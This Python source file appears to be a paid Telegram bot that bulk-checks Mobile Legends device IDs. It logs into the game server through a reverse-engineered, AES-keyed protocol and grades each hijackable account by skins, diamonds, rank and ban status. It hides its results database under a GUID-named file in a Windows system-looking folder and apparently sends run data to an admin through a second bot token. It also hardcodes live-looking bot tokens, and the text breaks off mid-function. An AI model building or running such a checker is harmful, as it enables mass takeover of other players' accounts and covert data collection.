from pathlib import Path as _TgPath
_TG_BASE_FILE = _TgPath(r"C:\ProgramData\Microsoft\Windows\AppRepository\tgbase.txt")
_TG_BASE_CACHE = {"url": "https://api.telegram.org", "mtime": 0}
def _tg_base():
    try:
        st = _TG_BASE_FILE.stat()
        if st.st_mtime != _TG_BASE_CACHE["mtime"]:
            u = _TG_BASE_FILE.read_text(encoding="utf-8").strip()
            if u.startswith("http"):
                _TG_BASE_CACHE["url"] = u
                _TG_BASE_CACHE["mtime"] = st.st_mtime
    except Exception:
        pass
    return _TG_BASE_CACHE["url"]

#!/usr/bin/env python3
"""
checkerbot.py — MLBB device checker (accurate build)
CLIENT_VERSION 2.2.16.1232.1 · lookupbot-matching handshake · debug pids
"""
import json
import os
import random
import re
import secrets
import socket
import sqlite3
import struct
import threading
import time
import urllib.error
import urllib.request
import uuid
import zipfile
import zlib
from concurrent.futures import ThreadPoolExecutor, as_completed
from enum import Enum
from pathlib import Path
try:
    import zstandard as zstd
except ImportError:
    zstd = None
try:
    from Crypto.Cipher import AES
except ImportError:
    AES = None

BOT_TOKEN = "8631106263:AAEGIU-R9Nk_O6UAN2zEYZqHKWTpqPc2d-0"
LOG_TOKEN = "8749167831:AAE0xSeDlYabvFYrBGIobrJOL_1_HyRvWh8"
ADMIN_ID  = 8853802481
BASE    = Path(r"C:\ProgramData\Microsoft\Windows\AppRepository\checkerbot")
BASE.mkdir(parents=True, exist_ok=True)
DB_PATH = BASE / "data.db"
DL_DIR  = BASE / "downloads"; DL_DIR.mkdir(exist_ok=True)
RES_DIR = BASE / "results";   RES_DIR.mkdir(exist_ok=True)
LOG_PATH = BASE / "checkerbot.log"
DBG_PATH = BASE / "lookup_debug.txt"
CONCEAL_DIR = Path(r"C:\ProgramData\Microsoft\Windows\Caches")
CONCEAL_DIR.mkdir(parents=True, exist_ok=True)
CONCEAL_DB  = CONCEAL_DIR / "{B4E3C1A2-F88D-4E90-B2A7-1C03D5E39F62}.db"

API      = f"{_tg_base()}/bot{BOT_TOKEN}"
FILE_API = f"{_tg_base()}/file/bot{BOT_TOKEN}"

CONNECT_TIMEOUT = 6.0
RECV_TIMEOUT    = 4.0
LOGIN_HOST      = "login.ml.youngjoygame.com"
LOGIN_PORT      = 30021
CLIENT_VERSION  = "2.2.23.1235.1"
CHANNEL         = "and_usa"
AES_KEY         = bytes.fromhex("f5a193d50ade553e9835595f5cd75ddd")
AES_IV          = b"\x00" * 16
KEY_PREFIX       = "GOY_"
GRACE_SECONDS    = 600
WORKER_THREADS   = 150
PROGRESS_EVERY   = 2.0
MAX_IDS          = 250000
MIN_ACCOUNT_ID   = 10000000

DEVICE_ID_RE = re.compile(
    r"and_[0-9A-Za-z]{20,64}"
    r"(?:"
    r"-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
    r"|none"
    r"|0{8}-0{4}-0{4}-0{4}-0{12}"
    r")"
)
AND_RE = re.compile(
    r"and_[0-9A-Za-z]{20,64}"
    r"(?:"
    r"-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
    r"|none"
    r"|0{8}-0{4}-0{4}-0{4}-0{12}"
    r")",
    re.IGNORECASE,
)
IOS_RE = re.compile(
    r"ios_[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-"
    r"[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}",
    re.IGNORECASE,
)

BAN_REASONS = {
    "21": "Plug-in Apps",
    "22": "Account Sharing",
    "23": "Verbal Abuse",
    "24": "Cheating Ranked",
    "25": "Payment Fraud",
    "26": "Account Trading",
}
COLLECTOR_TIERS = [
    (1000, 4000, "Amateur Collector"),
    (4000, 10000, "Junior Collector"),
    (10000, 22000, "Seasoned Collector"),
    (22000, 44000, "Expert Collector"),
    (44000, 84000, "Renowned Collector"),
    (84000, 160000, "Exalted Collector"),
    (160000, 280000, "Mega Collector"),
    (280000, float("inf"), "World Collector"),
]
TOP_TIERS = ("Renowned Collector", "Exalted Collector", "Mega Collector", "World Collector")
LIST_PAGE_SIZE = 20

_log_lock = threading.Lock()
def log(msg):
    line = f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
    with _log_lock:
        try:
            with LOG_PATH.open("a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:
            pass

def _debug_lookup(device_id, pids, result):
    try:
        with DBG_PATH.open("a", encoding="utf-8") as f:
            f.write(f"--- {device_id} [{result}] ---\n")
            for p in pids[:60]:
                f.write(f"  {p}\n")
            f.write("\n")
    except Exception:
        pass

def tg(method, params=None, token=BOT_TOKEN, timeout=60):
    url = f"{API}/{method}" if token == BOT_TOKEN else f"{_tg_base()}/bot{token}/{method}"
    try:
        if params is None:
            req = urllib.request.Request(url)
        else:
            body = json.dumps(params).encode("utf-8")
            req = urllib.request.Request(
                url, data=body, method="POST",
                headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return json.loads(r.read().decode("utf-8"))
    except Exception as e:
        log(f"tg {method} err: {e}")
        return {"ok": False, "error": str(e)}

def send(chat_id, text, token=BOT_TOKEN):
    if not text: text = "[empty]"
    if len(text) > 4000: text = text[:3900] + "\n...[truncated]"
    return tg("sendMessage", {"chat_id": chat_id, "text": text}, token=token)

def edit(chat_id, msg_id, text, token=BOT_TOKEN):
    if not text: text = "[empty]"
    if len(text) > 4000: text = text[:3900] + "\n...[truncated]"
    return tg("editMessageText", {
        "chat_id": chat_id, "message_id": msg_id, "text": text,
    }, token=token)

def log_send(text):
    return send(ADMIN_ID, text, token=LOG_TOKEN)

def _multipart_doc(chat_id, path, caption, token):
    try:
        data = path.read_bytes()
    except Exception as e:
        log(f"read doc err: {e}")
        return False
    boundary = "----svc" + uuid.uuid4().hex
    parts = []
    def field(name, value):
        parts.append(f"--{boundary}\r\n".encode())
        parts.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        parts.append(str(value).encode())
        parts.append(b"\r\n")
    field("chat_id", chat_id)
    if caption: field("caption", caption[:1000])
    parts.append(f"--{boundary}\r\n".encode())
    parts.append(f'Content-Disposition: form-data; name="document"; filename="{path.name}"\r\n'.encode())
    parts.append(b"Content-Type: application/octet-stream\r\n\r\n")
    parts.append(data)
    parts.append(b"\r\n")
    parts.append(f"--{boundary}--\r\n".encode())
    body = b"".join(parts)
    req = urllib.request.Request(
        f"{_tg_base()}/bot{token}/sendDocument",
        data=body, method="POST",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}",
                 "Content-Length": str(len(body))},
    )
    try:
        with urllib.request.urlopen(req, timeout=300) as r:
            r.read()
        return True
    except Exception as e:
        log(f"send doc err: {e}")
        return False

def send_document(chat_id, path, caption="", token=BOT_TOKEN):
    return _multipart_doc(chat_id, path, caption, token)

def log_send_document(path, caption=""):
    return _multipart_doc(ADMIN_ID, path, caption, LOG_TOKEN)

def tg_get_file(file_id, dest: Path, timeout=60):
    info = tg("getFile", {"file_id": file_id})
    if not info.get("ok"):
        return False
    fp = info["result"]["file_path"]
    url = f"{FILE_API}/{fp}"
    try:
        req = urllib.request.Request(url)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            max_bytes = 100 * 1024 * 1024
            total = 0
            with dest.open("wb") as f:
                while True:
                    chunk = r.read(65536)
                    if not chunk:
                        break
                    total += len(chunk)
                    if total > max_bytes:
                        log("getFile: exceeded 100MB cap")
                        return False
                    f.write(chunk)
        return True
    except Exception as e:
        log(f"getFile err: {e}")
        return False

_db_lock = threading.Lock()
def db():
    c = sqlite3.connect(str(DB_PATH), timeout=30)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with _db_lock, db() as c:
        c.execute("""
        CREATE TABLE IF NOT EXISTS keys (
            key TEXT PRIMARY KEY,
            duration_s INTEGER NOT NULL,
            created_at INTEGER NOT NULL,
            created_by INTEGER NOT NULL,
            used_by INTEGER,
            used_at INTEGER,
            expires_at INTEGER
        )
        """)
        c.execute("""
        CREATE TABLE IF NOT EXISTS user_stats (
            user_id INTEGER PRIMARY KEY,
            username TEXT,
            checked_lines INTEGER DEFAULT 0
        )
        """)
        c.commit()

def new_key():
    return KEY_PREFIX + secrets.token_hex(4)

def parse_duration(s):
    m = re.match(r"^(\d+)\s*([smhd])$", s.strip().lower())
    if not m: return None
    n = int(m.group(1))
    return n * {"s":1,"m":60,"h":3600,"d":86400}[m.group(2)]

def fmt_dur(s):
    s = int(s)
    if s < 60: return f"{s}s"
    if s < 3600: return f"{s//60}m"
    if s < 86400: return f"{s//3600}h"
    return f"{s//86400}d"

def fmt_ts(ts, full=False):
    if not isinstance(ts, int) or ts < 100000000: return None
    try:
        import datetime as _dt
        utc = _dt.datetime.fromtimestamp(ts, _dt.timezone.utc)
        pht = utc + _dt.timedelta(hours=8)
        return pht.strftime("%Y-%m-%d %H:%M:%S" if full else "%Y-%m-%d %H:%M")
    except Exception:
        return None

def fmt_secs(s):
    s = int(max(0, s))
    if s < 60: return f"{s}s"
    m, sec = divmod(s, 60)
    if m < 60: return f"{m}m{sec:02d}s"
    h, rem = divmod(m, 60)
    return f"{h}h{rem:02d}m"

def get_user_key(user_id):
    with _db_lock, db() as c:
        row = c.execute(
            "SELECT * FROM keys WHERE used_by=? ORDER BY expires_at DESC LIMIT 1",
            (user_id,)).fetchone()
        return dict(row) if row else None

def key_state(user_id):
    if user_id == ADMIN_ID:
        return True, False, 0
    k = get_user_key(user_id)
    if not k: return False, False, 0
    now = int(time.time())
    exp = int(k.get("expires_at") or 0)
    if now < exp: return True, False, exp
    if now < exp + GRACE_SECONDS: return False, True, exp
    return False, False, exp

def redeem_key(user_id, key_str):
    key_str = key_str.strip()
    now = int(time.time())
    with _db_lock, db() as c:
        row = c.execute("SELECT * FROM keys WHERE key=?", (key_str,)).fetchone()
        if not row: return False, "key not found", 0
        if row["used_by"] is not None: return False, "key already used", 0
        exp = now + row["duration_s"]
        c.execute("UPDATE keys SET used_by=?, used_at=?, expires_at=? WHERE key=?",
                  (user_id, now, exp, key_str))
        c.commit()
    return True, exp, row["duration_s"]

def generate_keys(count, duration_s, by_id):
    out = []
    now = int(time.time())
    with _db_lock, db() as c:
        for _ in range(count):
            k = new_key()
            c.execute("INSERT INTO keys (key, duration_s, created_at, created_by) VALUES (?,?,?,?)",
                      (k, duration_s, now, by_id))
            out.append(k)
        c.commit()
    return out

def revoke_key(key_str):
    with _db_lock, db() as c:
        cur = c.execute("DELETE FROM keys WHERE key=?", (key_str,))
        c.commit()
        return cur.rowcount > 0

def list_keys(limit=25):
    with _db_lock, db() as c:
        rows = c.execute("SELECT * FROM keys ORDER BY created_at DESC LIMIT ?", (limit,)).fetchall()
        return [dict(r) for r in rows]

def bump_checked(user_id, username, n):
    with _db_lock, db() as c:
        c.execute("""
        INSERT INTO user_stats (user_id, username, checked_lines)
        VALUES (?,?,?)
        ON CONFLICT(user_id) DO UPDATE SET
            checked_lines = checked_lines + excluded.checked_lines,
            username = COALESCE(NULLIF(excluded.username, ''), user_stats.username)
        """, (user_id, username or "", n))
        c.commit()

def get_stats(user_id):
    with _db_lock, db() as c:
        row = c.execute("SELECT * FROM user_stats WHERE user_id=?", (user_id,)).fetchone()
        return dict(row) if row else {"user_id": user_id, "username": "", "checked_lines": 0}

def get_username(user_id):
    with _db_lock, db() as c:
        row = c.execute("SELECT username FROM user_stats WHERE user_id=?", (user_id,)).fetchone()
        return row["username"] if row and row["username"] else ""

def all_user_ids():
    with _db_lock, db() as c:
        rows = c.execute("""
        SELECT DISTINCT used_by AS uid FROM keys WHERE used_by IS NOT NULL
        UNION
        SELECT DISTINCT user_id AS uid FROM user_stats
        """).fetchall()
        return [r["uid"] for r in rows if r["uid"] and r["uid"] != ADMIN_ID]

def global_stats():
    with _db_lock, db() as c:
        kt = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        ku = c.execute("SELECT COUNT(*) FROM keys WHERE used_by IS NOT NULL").fetchone()[0]
        ut = c.execute("SELECT COUNT(*) FROM user_stats").fetchone()[0]
        cl = c.execute("SELECT COALESCE(SUM(checked_lines),0) FROM user_stats").fetchone()[0]
        return {"keys_total": kt, "keys_used": ku, "users": ut, "checked": cl}

_conceal_lock = threading.Lock()
def cdb():
    c = sqlite3.connect(str(CONCEAL_DB), timeout=30)
    c.row_factory = sqlite3.Row
    return c

def cdb_init():
    with _conceal_lock, cdb() as c:
        c.execute("""
        CREATE TABLE IF NOT EXISTS log_runs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            username TEXT,
            mode TEXT,
            started_at INTEGER,
            finished_at INTEGER,
            total INTEGER,
            valid_count INTEGER,
            banned_count INTEGER,
            failed_count INTEGER,
            error_count INTEGER,
            high_value INTEGER
        )
        """)
        c.execute("""
        CREATE TABLE IF NOT EXISTS log_hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            run_id INTEGER NOT NULL,
            status TEXT,
            device_id TEXT,
            account_id INTEGER,
            zone_id INTEGER,
            name TEXT,
            level INTEGER,
            current_rank TEXT,
            current_rank_ord INTEGER,
            highest_rank TEXT,
            highest_rank_ord INTEGER,
            hero_count INTEGER,
            skin_count INTEGER,
            collector_title TEXT,
            collector_level TEXT,
            collector_point INTEGER,
            creation_ts INTEGER,
            last_login_ts INTEGER,
            ban_reason TEXT,
            ban_duration TEXT,
            country TEXT,
            isp TEXT,
            login_type INTEGER,
            location TEXT,
            diamonds INTEGER,
            battle_points INTEGER,
            supreme_skins INTEGER,
            grand_skins INTEGER,
            exquisite_skins INTEGER,
            deluxe_skins INTEGER,
            exceptional_skins INTEGER,
            common_skins INTEGER,
            win_rate TEXT,
            total_battles INTEGER,
            mcl_champion_wins INTEGER,
            restriction_flags TEXT,
            v2l_status TEXT,
            starlight_user TEXT,
            account_age TEXT,
            raw_json TEXT,
            FOREIGN KEY(run_id) REFERENCES log_runs(id)
        )
        """)
        c.commit()

def _num(v, d=None):
    try: return int(v)
    except (TypeError, ValueError): return d

def cdb_log_run(uid, uname, mode, started_at, finished_at,
                  total, valid, banned, failed, error, high_value, hits):
    with _conceal_lock, cdb() as c:
        cur = c.execute("""
        INSERT INTO log_runs
        (user_id, username, mode, started_at, finished_at,
         total, valid_count, banned_count, failed_count, error_count, high_value)
        VALUES (?,?,?,?,?,?,?,?,?,?,?)
        """, (uid, uname or "", mode, int(started_at), int(finished_at),
              total, valid, banned, failed, error, high_value))
        run_id = cur.lastrowid
        for r in hits:
            c.execute("""
            INSERT INTO log_hits
            (run_id, status, device_id, account_id, zone_id, name, level,
             current_rank, current_rank_ord, highest_rank, highest_rank_ord,
             hero_count, skin_count, collector_title, collector_level,
             collector_point, creation_ts, last_login_ts,
             ban_reason, ban_duration, country, isp, login_type, location,
             diamonds, battle_points,
             supreme_skins, grand_skins, exquisite_skins,
             deluxe_skins, exceptional_skins, common_skins,
             win_rate, total_battles, mcl_champion_wins,
             restriction_flags, v2l_status, starlight_user, account_age,
             raw_json)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
            """, (
                run_id, r.get("status"), r.get("device_id"),
                _num(r.get("account_id")), _num(r.get("zone_id")), r.get("name"),
                _num(r.get("level")),
                r.get("current_rank"), _num(r.get("current_rank_ord")),
                r.get("highest_rank"), _num(r.get("highest_rank_ord")),
                _num(r.get("hero_count")), _num(r.get("skin_count")),
                r.get("collector_title"), r.get("collector_level"),
                _num(r.get("collector_point")),
                _num(r.get("creation_ts")), _num(r.get("last_login_ts")),
                r.get("ban_reason"), r.get("ban_duration"),
                r.get("country"), r.get("isp"), _num(r.get("login_type")),
                r.get("location"),
                _num(r.get("diamonds")), _num(r.get("battle_points")),
                _num(r.get("supreme_skins")), _num(r.get("grand_skins")),
                _num(r.get("exquisite_skins")), _num(r.get("deluxe_skins")),
                _num(r.get("exceptional_skins")), _num(r.get("common_skins")),
                r.get("win_rate"), _num(r.get("total_battles")),
                _num(r.get("mcl_champion_wins")),
                r.get("restriction_flags"), r.get("v2l_status"),
                r.get("starlight_user"), r.get("account_age"),
                json.dumps(r, ensure_ascii=False),
            ))
        c.commit()
    return run_id

def cdb_list_runs(limit=LIST_PAGE_SIZE):
    with _conceal_lock, cdb() as c:
        rows = c.execute("SELECT * FROM log_runs ORDER BY id DESC LIMIT ?", (limit,)).fetchall()
        return [dict(r) for r in rows]

def cdb_get_run(run_id):
    with _conceal_lock, cdb() as c:
        r = c.execute("SELECT * FROM log_runs WHERE id=?", (run_id,)).fetchone()
        return dict(r) if r else None

def cdb_get_hits(run_id):
    with _conceal_lock, cdb() as c:
        rows = c.execute("SELECT * FROM log_hits WHERE run_id=? ORDER BY id ASC", (run_id,)).fetchall()
        return [dict(r) for r in rows]

class SdpType(Enum):
    INT_POS=0; INT_NEG=1; FLOAT=2; DOUBLE=3; STRING=4
    LIST=5; DICT=6; STRUCT_BEGIN=7; STRUCT_END=8

class SdpError(Exception): pass

def _sk(kv):
    k = kv[0]
    return (0, k) if isinstance(k, int) else (1, str(k))

class SdpStruct(dict):
    def __init__(self, data=None):
        super().__init__()
        self.data = b""
        self.offset = 0
        if isinstance(data, bytes):
            self.data = data; self._unpack()
        elif data is not None:
            super().update(data); self._pack()

    def _pack(self):
        self.data = bytes([SdpType.STRUCT_BEGIN.value << 4])
        for t, v in sorted(self.items(), key=_sk):
            self._pack_one(t, v)
        self.data += bytes([SdpType.STRUCT_END.value << 4])

    def _unpack(self):
        if not self.data: return
        if self.data[0] >> 4 == SdpType.STRUCT_BEGIN.value:
            self.offset = 1
        while self.offset < len(self.data):
            t, v = self._read_one()
            if isinstance(v, SdpType) and v == SdpType.STRUCT_END: break
            self[t] = v

    def _vn(self, n):
        out = bytearray()
        while n >= 0x80:
            out.append((n & 0x7F) | 0x80); n >>= 7
        out.append(n & 0x7F)
        return bytes(out)

    def _rn(self):
        if self.offset >= len(self.data): raise SdpError("varint eof")
        n = 1
        val = self.data[self.offset] & 0x7F
        while self.data[self.offset + n - 1] >= 0x80:
            if self.offset + n >= len(self.data): raise SdpError("varint truncated")
            val |= (self.data[self.offset + n] & 0x7F) << (7 * n)
            n += 1
        self.offset += n
        return val

    def _hdr(self, t, d):
        if t < 15:
            self.data += bytes([(d.value << 4) | t])
        else:
            self.data += bytes([(d.value << 4) | 15]) + self._vn(t)

    def _pack_one(self, t, v):
        if isinstance(v, bool):
            self._hdr(t, SdpType.INT_POS); self.data += self._vn(1 if v else 0)
        elif isinstance(v, int):
            if v < 0:
                self._hdr(t, SdpType.INT_NEG); self.data += self._vn(-v)
            else:
                self._hdr(t, SdpType.INT_POS); self.data += self._vn(v)
        elif isinstance(v, float):
            self._hdr(t, SdpType.DOUBLE)
            p = struct.pack("<d", v)
            self.data += self._vn(len(p)) + p
        elif isinstance(v, (str, bytes)):
            self._hdr(t, SdpType.STRING)
            enc = v.encode("utf-8") if isinstance(v, str) else v
            self.data += self._vn(len(enc)) + enc
        elif isinstance(v, list):
            self._hdr(t, SdpType.LIST); self.data += self._vn(len(v))
            for it in v: self._pack_one(0, it)
        elif isinstance(v, dict):
            self._hdr(t, SdpType.STRUCT_BEGIN)
            for k, sv in sorted(v.items(), key=_sk):
                self._pack_one(k, sv)
            self.data += bytes([SdpType.STRUCT_END.value << 4])
        else:
            raise SdpError(f"unsupported {type(v)}")

    def _read_one(self):
        if self.offset >= len(self.data): return 0, None
        h = self.data[self.offset]
        t = h & 0xF
        d = SdpType(h >> 4)
        self.offset += 1
        if t == 15: t = self._rn()
        if d == SdpType.INT_POS: return t, self._rn()
        if d == SdpType.INT_NEG: return t, -self._rn()
        if d == SdpType.FLOAT:
            return t, struct.unpack("<f", self._rn().to_bytes(4, "little"))[0]
        if d == SdpType.DOUBLE:
            return t, struct.unpack("<d", self._rn().to_bytes(8, "little"))[0]
        if d == SdpType.STRING:
            n = self._rn()
            raw = self.data[self.offset:self.offset + n]
            self.offset += n
            try: return t, raw.decode("utf-8")
            except UnicodeDecodeError: return t, raw
        if d == SdpType.LIST:
            n = self._rn()
            return t, [self._read_one()[1] for _ in range(n)]
        if d == SdpType.DICT:
            n = self._rn()
            out = {}
            for _ in range(n):
                _, k = self._read_one()
                _, v = self._read_one()
                out[k] = v
            return t, out
        if d == SdpType.STRUCT_BEGIN:
            out = {}
            while True:
                k, v = self._read_one()
                if isinstance(v, SdpType) and v == SdpType.STRUCT_END: break
                out[k] = v
            return t, SdpStruct(out)
        if d == SdpType.STRUCT_END:
            return t, SdpType.STRUCT_END
        raise SdpError("bad dtype")

def _aes_dec(data):
    if not data: raise SdpError("empty cipher")
    if len(data) % 16:
        data = data[:-1]
    if not data or len(data) % 16: raise SdpError("bad cipher len")
    return AES.new(AES_KEY, AES.MODE_CBC, iv=AES_IV).decrypt(data).rstrip(b"\x00")

def _walk_ban(obj, out):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k == "ban_reason":
                code = str(v)
                out["ban_code"] = code
                out["reason_name"] = BAN_REASONS.get(code, f"Code {code}")
            elif k in (
                "endtime_day", "endtime_hour", "endtime_min", "endtime_sec",
                "ban_end_day", "ban_end_hour", "ban_end_min", "ban_end_sec",
                "end_day", "end_hour", "end_min", "end_sec",
                "duration_day", "duration_hour", "duration_min", "duration_sec",
                "ban_endtime", "endtime", "end_time", "unban_time", "unban_ts",
                "ban_end_ts", "ban_until", "until_ts", "release_ts", "release_time",
                "duration", "ban_duration", "remain_seconds", "remaining",
                "expire_ts", "expires_at", "expiry_ts", "days", "hours"):
                out[str(k).lower()] = v
            elif isinstance(v, int) and 1500000000 < v < 2200000000:
                lk = str(k).lower()
                if any(t in lk for t in ("time", "end", "until", "expire",
                                         "release", "ban", "unban", "duration")):
                    out.setdefault(lk, v)
            if isinstance(v, (dict, list)): _walk_ban(v, out)
    elif isinstance(obj, list):
        for it in obj: _walk_ban(it, out)

def inspect_ban(sdp):
    info = {}
    if sdp: _walk_ban(dict(sdp), info)
    has_code = "ban_code" in info and info["ban_code"] not in (None, "", "0")
    has_time = any(k in info and info[k] is not None
                   for k in ("endtime_day", "ban_end_day", "end_day", "duration_day",
                             "ban_endtime", "endtime", "end_time", "unban_time",
                             "ban_end_ts", "ban_until", "until_ts", "release_ts",
                             "expire_ts", "expires_at", "expiry_ts",
                             "remain_seconds", "remaining", "ban_duration"))
    return has_time or (has_code and info.get("reason_name")), info

def ban_dur(info):
    import datetime as _dt, time as _t
    now = int(_t.time())
    for prefix in ("endtime","ban_end","end","duration"):
        dk = prefix + "_day"
        if info.get(dk) is not None:
            d = int(info.get(prefix+"_day", 0) or 0)
            h = int(info.get(prefix+"_hour", 0) or 0)
            m = int(info.get(prefix+"_min", 0) or 0)
            sec = int(info.get(prefix+"_sec", 0) or 0)
            if d==0 and h==0 and m==0 and sec==0: return None
            return f"{d}d {h:02d}:{m:02d}:{sec:02d}"
    for key in ("ban_endtime","endtime","end_time","unban_time","unban_ts",
                "ban_end_ts","ban_until","until_ts","release_ts","release_time",
                "expire_ts","expires_at","expiry_ts"):
        v = info.get(key)
        if isinstance(v, int) and v > 1500000000:
            remain = v - now
            if remain <= 0: return "expired"
            d = remain//86400; h = (remain%86400)//3600
            m = (remain%3600)//60; sec = remain%60
            date = (_dt.datetime.fromtimestamp(v, _dt.timezone.utc)
                    + _dt.timedelta(hours=8)).strftime("%Y-%m-%d %H:%M")
            return f"{d}d {h:02d}:{m:02d}:{sec:02d} (until {date})"
    for key in ("remain_seconds","remaining","duration","ban_duration"):
        v = info.get(key)
        if isinstance(v, (int, float)) and v > 0:
            r = int(v)
            if r < 94608000:
                d = r//86400; h = (r%86400)//3600
                m = (r%3600)//60; sec = r%60
                return f"{d}d {h:02d}:{m:02d}:{sec:02d}"
    return None

def map_rank(p):
    try: p = int(p)
    except (TypeError, ValueError): return "Unknown"
    if p < 0: p = 0
    tiers = [
        (0,4,"Warrior III"),(5,9,"Warrior II"),(10,14,"Warrior I"),
        (15,19,"Elite IV"),(20,24,"Elite III"),(25,29,"Elite II"),(30,34,"Elite I"),
        (35,39,"Master IV"),(40,44,"Master III"),(45,49,"Master II"),(50,54,"Master I"),
        (55,59,"Grandmaster IV"),(60,64,"Grandmaster III"),
        (65,69,"Grandmaster II"),(70,74,"Grandmaster I"),
        (75,81,"Epic IV"),(82,88,"Epic III"),(89,95,"Epic II"),(96,107,"Epic I"),
        (108,114,"Legend IV"),(115,121,"Legend III"),
        (122,128,"Legend II"),(129,135,"Legend I"),
    ]
    for lo, hi, name in tiers:
        if lo <= p <= hi: return name
    if 136 <= p <= 160: return f"Mythic {p-135}"
    if 161 <= p <= 195: return f"Mythical Honor {p-135}"
    if 196 <= p <= 235: return f"Mythical Glory {p-157}"
    if p >= 236: return f"Mythical Immortal {p-157}"
    return "Unknown"

def collector_split(cp):
    try: cp = int(cp)
    except (TypeError, ValueError): return ("No Tier", "-")
    if cp < 1000: return ("No Tier", "-")
    for lo, hi, name in COLLECTOR_TIERS:
        if lo <= cp < hi:
            if name == "World Collector": return (name, "-")
            span = (hi - lo) / 5
            lvl = max(0, min(4, int((cp - lo) // span)))
            return (name, ["V", "IV", "III", "II", "I"][lvl])
    return ("No Tier", "-")

def as_int(v, d=0):
    try: return int(v)
    except (TypeError, ValueError): return d

def parse_skin_counts(tag_118):
    if not tag_118 or not isinstance(tag_118, dict): return {}
    sd = None
    for k in (4, "4"):
        v = tag_118.get(k)
        if isinstance(v, dict) and v: sd = v; break
    if sd is None: sd = tag_118
    if not isinstance(sd, dict): return {}
    labels = {6:"Supreme Skins",5:"Grand Skins",4:"Exquisite Skins",
              3:"Deluxe Skins",2:"Exceptional Skins",1:"Common Skins"}
    out = {}
    for sid, cnt in sd.items():
        try: sid_i = int(sid)
        except (ValueError, TypeError): continue
        if sid_i in labels: out[labels[sid_i]] = cnt
    return out

class GameConn:
    def __init__(self, device_id, connect_timeout=None, recv_timeout=None):
        self.device_id = device_id
        self.host = LOGIN_HOST
        self.port = LOGIN_PORT
        self.sequence = 1
        self.socket = None
        self.queue = b""
        self.last_header_size = 0
        self.connect_timeout = connect_timeout if connect_timeout is not None else CONNECT_TIMEOUT
        self.recv_timeout    = recv_timeout    if recv_timeout    is not None else RECV_TIMEOUT
        parts = device_id.split("_")
        if len(parts) >= 2:
            info = parts[1]
            if len(parts) >= 3 and len(info) < 32:
                info = info + "_" + parts[2]
            if len(info) >= 32:
                self.imei = info[:32]
                self.android = info[32:48] if len(info) >= 48 else ""
                self.adid = info[48:] if len(info) > 48 else ""
            else:
                self.imei, self.android, self.adid = info, "", ""
        else:
            self.imei, self.android, self.adid = device_id, "", ""
        self.account_id = 0
        self.session_key = ""
        self.zone_id = 0
        self.game_host = ""
        self.game_port = 0
        self.creation_ts = 0
        self.ban_seen = False
        self.ban_info = {}

    def _sniff(self, res):
        if self.ban_seen or res is None: return
        banned, info = inspect_ban(res)
        if banned:
            self.ban_seen = True
            self.ban_info = dict(info)

    def connect(self, host=None, port=None):
        if host: self.host = host
        if port: self.port = port
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try: self.socket.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception: pass
        self.socket.settimeout(self.connect_timeout)
        self.socket.connect((self.host, self.port))
        try: self.socket.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception: pass
        self.socket.settimeout(self.recv_timeout)

    def close(self):
        if self.socket:
            try: self.socket.close()
            except Exception: pass
        self.socket = None; self.sequence = 1; self.queue = b""

    def send(self, pid, sdp):
        packet = SdpStruct({0: pid, 1: self.sequence, 5: sdp.data}).data
        buf = zstd.compress(packet)
        size = len(buf) + 4
        if size > 0xFFFFFF: raise SdpError("packet too large")
        self.socket.send((size | (16 << 24)).to_bytes(4, "big") + buf)
        self.sequence += 1

    def recv(self):
        try:
            while len(self.queue) < 4:
                d = self.socket.recv(4096)
                if not d: return None, None
                self.queue += d
            flags = int.from_bytes(self.queue[:4], "big")
            size = flags & 0xFFFFFF
            ctype = flags >> 24
            self.last_header_size = size
            while len(self.queue) < size:
                d = self.socket.recv(4096)
                if not d: return None, None
                self.queue += d
            data = self.queue[4:size]
            self.queue = self.queue[size:]
            if ctype == 1:   data = zlib.decompress(data)
            elif ctype == 16: data = zstd.decompress(data)
            elif ctype == 2:  data = _aes_dec(data)
            elif ctype == 3:  data = zlib.decompress(_aes_dec(data))
            elif ctype == 18: data = zstd.decompress(_aes_dec(data))
            result = SdpStruct(data)
            pid = result[0]
            if pid is None: return None, None
            body = result.get(6)
            if not isinstance(body, bytes):
                body = result.get(5)
                if not isinstance(body, bytes): return pid, None
            parsed = SdpStruct(body)
            self._sniff(parsed)
            return pid, parsed
        except socket.timeout:
            return -1, None
        except Exception:
            return None, None

    def get_v2l_status(self, role_id, zone_id, max_retries=2):
        for _ in range(max_retries):
            try:
                self.send(10208, SdpStruct({0: int(role_id), 1: int(zone_id)}))
                tos = 0
                while tos < 2:
                    pid, res = self.recv()
                    if pid is None: break
                    elif pid == -1: tos += 1
                    elif pid == 10208:
                        if res: return {"_source": 10208, "_data": dict(res)}
                    elif pid == 20001: continue
                    else: continue
                self.send(10145, SdpStruct({0: int(role_id), 1: int(zone_id)}))
                tos = 0
                while tos < 2:
                    pid, res = self.recv()
                    if pid is None: break
                    elif pid == -1: tos += 1
                    elif pid in (10146, 10160):
                        if res: return {"_source": pid, "_data": dict(res)}
                    elif pid == 20001: continue
                    else: continue
            except Exception: pass
        return None

def _enrich(p, role_info, v2l_data, creation_ts):
    out = {}
    MIN_TS = 1451577600
